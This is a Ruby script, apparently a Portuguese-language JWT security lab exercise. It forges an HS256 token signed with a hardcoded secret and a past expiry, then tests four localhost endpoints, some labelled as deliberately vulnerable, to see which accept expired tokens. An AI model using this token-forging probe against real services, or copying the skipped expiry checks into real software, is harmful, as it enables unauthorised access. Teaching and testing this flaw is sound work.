#!/usr/bin/env ruby
require 'base64'
require 'json'
require 'net/http'
require 'uri'

BASE    = "http://localhost:3000"
SECRET  = "secret"

puts "=" * 55
puts "DESAFIO 04 — Token expirado"
puts "=" * 55
puts ""

header  = { "alg" => "HS256", "typ" => "JWT" }
payload = {
  "sub"  => "42",
  "role" => "user",
  "iat"  => (Time.now - 7200).to_i,
  "exp"  => (Time.now - 3600).to_i
}

enc = ->(h) { Base64.urlsafe_encode64(h.to_json, padding: false) }

header_enc  = enc.(header)
payload_enc = enc.(payload)
signing_input = "#{header_enc}.#{payload_enc}"

require 'openssl'
digest    = OpenSSL::Digest::SHA256.new
sig_bytes = OpenSSL::HMAC.digest(digest, SECRET, signing_input)
sig_enc   = Base64.urlsafe_encode64(sig_bytes, padding: false)

expired_token = "#{signing_input}.#{sig_enc}"

puts "Token criado com exp no PASSADO:"
puts "  iat: #{Time.at(payload['iat'])} (emitido há 2h)"
puts "  exp: #{Time.at(payload['exp'])} (expirado há 1h)"
puts ""
puts "Token: #{expired_token[0..80]}..."
puts ""

endpoints = {
  "/api/profile"       => "decode_vulnerable (alg:none check)",
  "/api/books"         => "decode_no_exp (SEM verificação de exp) ← VULNERÁVEL",
  "/api/orders"        => "decode_secure (COM verificação de exp)",
  "/api/legacy/export" => "decode_no_exp (SEM verificação de exp) ← VULNERÁVEL"
}

puts "Testando endpoints com token EXPIRADO:"
puts ""
puts sprintf("%-30s %s", "ENDPOINT", "HTTP STATUS / RESULTADO")
puts "-" * 60

endpoints.each do |path, desc|
  uri = URI("#{BASE}#{path}")
  req = Net::HTTP::Get.new(uri)
  req["Authorization"] = "Bearer #{expired_token}"
  req["Accept"]        = "application/json"

  begin
    res = Net::HTTP.start(uri.hostname, uri.port) { |h| h.request(req) }
    status   = res.code
    body     = JSON.parse(res.body) rescue {}
    vuln     = status == "200" ? "← VULNERÁVEL (aceita expirado)" : "(rejeita corretamente)"
    puts sprintf("%-30s %s %s", path, status, vuln)
  rescue => e
    puts sprintf("%-30s ERRO: %s", path, e.message)
  end
end

puts ""
puts "Endpoints vulneráveis aceitam tokens expirados (verify_expiration: false)"
puts "=" * 55
